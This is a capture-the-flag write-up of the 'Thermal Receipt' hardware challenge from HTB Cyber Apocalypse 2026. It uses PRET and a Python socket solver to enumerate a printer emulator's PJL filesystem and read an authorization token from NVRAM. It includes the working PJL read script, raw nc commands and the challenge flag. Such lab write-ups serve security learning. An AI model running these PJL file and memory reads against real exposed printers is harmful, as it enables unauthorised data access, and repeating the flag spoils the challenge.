---
title: "Thermal Receipt — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Hardware"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}"
tags: [hardware, pjl, printer, pret, nvram]
lang: en
---
# Thermal Receipt — HTB Cyber Apocalypse 2026: The Salt Crown

## TL;DR

The target exposes a **raw printer protocol** (PJL) on a TCP port. Using **PRET** (Printer Exploitation Toolkit) in PJL mode we walk the printer's flash filesystem, find an *electronic journal* of receipts, and identify the "right transaction" (`receipt_0003.txt`) whose authorization code is **stored in NVRAM** (`EJ_AUTH_0421 @ ADDR=53264 LEN=60`). A cold read of that NVRAM address returns zeros — the slot is only populated **on demand**. Reading the receipt (`@PJL FSUPLOAD`) in the *same job* lazily "recalls" the transaction and materialises the slot, after which `@PJL RNVRAM ADDRESS=53264…` returns the 60-byte token — the flag.

---

## 1. Reconnaissance

We are given only a connection string: `IP:PORT`. The scenario text is explicit:

> *"This is a printer challenge… the exposed service speaks a raw printer protocol, so PRET in PJL mode is the intended starting point. If the printer still remembers the right transaction, it may hold the authorization token…"*

First contact — the service accepts a TCP connection but is silent to naive PJL:

```bash
# TCP connects instantly, but a raw PJL INFO returns nothing
printf '\x1b%%-12345X@PJL INFO ID\r\n' | nc <IP> <PORT>   # -> no reply
```

Sending `@PJL INFO ID`, `@PJL INFO STATUS`, half-closing the write side, waiting 20 s — **nothing comes back**. The port is open, the handshake completes, but naive PJL gets no response.

**Key insight #1:** the emulator only answers PRET's *ECHO-delimited* handshake. PRET wraps every command batch with `@PJL ECHO <random-token>` and reads until it sees the token echoed back; without that synchronisation marker the emulator produces no output. This is why the challenge names PRET explicitly — it is not a hint, it is a requirement.

### Getting PRET running (environment note)

```bash
git clone --depth 1 https://github.com/RUB-NDS/PRET.git
pip install colorama
# On Windows/limited-locale consoles the ASCII-art banner crashes with a
# UnicodeEncodeError. Force UTF-8:
PYTHONUTF8=1 PYTHONIOENCODING=utf-8 python pret.py <IP>:<PORT> pjl
```

```
Connection to <IP>:<PORT> established
Device:   RiverGate RG-T80II Thermal Receipt Printer
```

We are talking to a **RiverGate RG-T80II Thermal Receipt Printer** emulator.

## 2. Enumerating the printer

PRET's PJL mode exposes the printer's flash volume like a filesystem.

```
info config        -> MODEL=RG-T80II  FIRMWARE=3.18  PERSONALITY=PJL,PCL,ESC/POS
                      EJOURNAL=ON
info variables     -> LANG=PJL  RET=ON  EJOURNAL=ON  EJINDEX=NVRAM [READONLY]
ls                 -> d  config
                      d  journal
                      -  readme.txt
                      d  spool
```

`EJOURNAL=ON` and `EJINDEX=NVRAM` are the thread to pull. The **journal** holds retained receipts:

```
ls journal
  -   17   last.txt
  -  191   receipt_0000.txt
  -  192   receipt_0001.txt
  -  195   receipt_0002.txt
  -  241   receipt_0003.txt
```

`last.txt` (17 bytes) simply contains **`receipt_0003.txt`** — a pointer to the "right transaction".

## 3. The right transaction

```
cat journal/receipt_0003.txt

EASTREACH RATION KIOSK
------------------------------
DATE: 2026-06-01 00:17:33
GATE: ASH-03
CARGO: BRINE FILTERS
SEAL FEE: 42.10
AUTH CODE: STORED IN NVRAM
NVRAM REF: EJ_AUTH_0421 ADDR=53264 LEN=60
------------------------------
```

The other receipts (`0000`–`0002`) carry inline `AUTH CODE: RG-xxxx-OK` values. Only `receipt_0003` defers its auth code to **NVRAM** at address **53264**, length **60**.

## 4. The trap: the NVRAM slot is empty until "recalled"

PRET can read NVRAM byte-by-byte via `@PJL RNVRAM ADDRESS=<n>`. A direct read of the documented range returns **all zeros**:

```python
# reading 53264..53323 -> every byte DATA=0
```

A reliable sweep of the printer's NVRAM finds only two populated regions:

- `~0x200` (512): the config string `MODEL=RG-T80II\0FW=3.18\0EJOURNAL=ON`
- `53248`: the ASCII **label** `EJ_AUTH_0421` — but the **value** at 53264 is zero.

So the slot *exists* (its name is there) but its value has not been materialised. This matches the scenario's conditional phrasing: *"**If** the printer still remembers the right transaction…"*.

> ### Two reliability gotchas worth documenting
> 1. **Read until idle, not until token.** Early reads were wildly inconsistent (the same address returning `77` then `0`). Cause: breaking the receive loop the instant the ECHO token appeared truncated in-flight data. Fix: read until the socket goes idle, then parse.
> 2. **The emulator truncates large jobs.** Batching hundreds of `RNVRAM` commands in one job drops responses. Small blocks (~30–50 addresses) per fresh connection are reliable.

## 5. Exploitation — trigger the recall, then read

The breakthrough: perform an action that makes the printer *touch* the transaction, **in the same PJL job**, immediately before reading NVRAM. Reading `receipt_0003.txt` via `@PJL FSUPLOAD` does exactly that — it lazily loads `EJ_AUTH_0421` into NVRAM.

```
baseline               -> ....................................   (zeros)
after FSUPLOAD rcpt3   -> HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b6…  (populated!)
after FSUPLOAD last    -> ....................................   (zeros again)
```

Only reading **receipt_0003** triggers the load. We then read the full 60 bytes.

### Final solver

See [`solve/solve.py`](solve/solve.py). It replicates PRET's ECHO-delimited handshake directly over a socket so we control the exact command ordering (trigger + read in one job):

```python
import socket, time, re, random
HOST, PORT = "TARGET_IP", TARGET_PORT
UEL = b"\x1b%-12345X"; EOL = b"\r\n"

def run(cmds, wait=15.0):
    s = socket.socket(); s.settimeout(3.0); s.connect((HOST, PORT))
    token = "DELIMITER" + str(random.randrange(2**16))
    body = EOL.join(c.encode() for c in cmds)
    s.sendall(UEL + body + EOL + b"@PJL ECHO " + token.encode() + EOL + EOL + UEL)
    data = b""; start = time.time()
    while time.time() - start < wait:
        try:
            chunk = s.recv(65536)
            if not chunk: break
            data += chunk
        except socket.timeout:
            break
    s.close(); return data

trigger = '@PJL FSUPLOAD NAME="0:/journal/receipt_0003.txt" OFFSET=0 SIZE=241'
full = {}
# split into two triggered jobs so the emulator does not truncate
for lo, hi in [(53264, 53294), (53294, 53324)]:
    cmds = [trigger] + [f'@PJL RNVRAM ADDRESS={a}' for a in range(lo, hi)]
    raw = run(cmds)
    for a, v in re.findall(rb"ADDRESS\s*=\s*(\d+)\s+DATA\s*=\s*(\d+)", raw):
        if int(v): full[int(a)] = int(v)
    time.sleep(0.3)

val = bytes(full.get(a, 0) for a in range(53264, 53324))
print(val.split(b"\x00")[0].decode())
```

```
HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}
```

## 6. Flag

```
HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}
```

## 7. Defensive takeaways

- **Network-exposed printers are a real attack surface.** PJL/PostScript/PCL on port 9100 expose a filesystem, NVRAM read/write, and job data. Never expose raw printer ports to untrusted networks; segment and firewall them.
- **Don't store secrets in printer NVRAM or job journals.** Retained "electronic journals" and NVRAM slots survive power cycles and are readable via standard PJL. Treat them as untrusted, world-readable storage.
- **Lazy materialisation is not access control.** Deferring a secret until "recall" only obscures it; any client that can trigger the recall path can read it.

## 8. Why it was rated *easy* but had a twist

The category, tool (PRET), and location (NVRAM) are all handed to you. The single non-obvious step is realising the slot is **empty on a cold read** and must be **recalled by reading the source receipt in the same job** — mirroring the flavour text almost literally. Everything else is standard PJL enumeration.

---

> **By Shakir Mahmood** — HTB & Instagram: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)
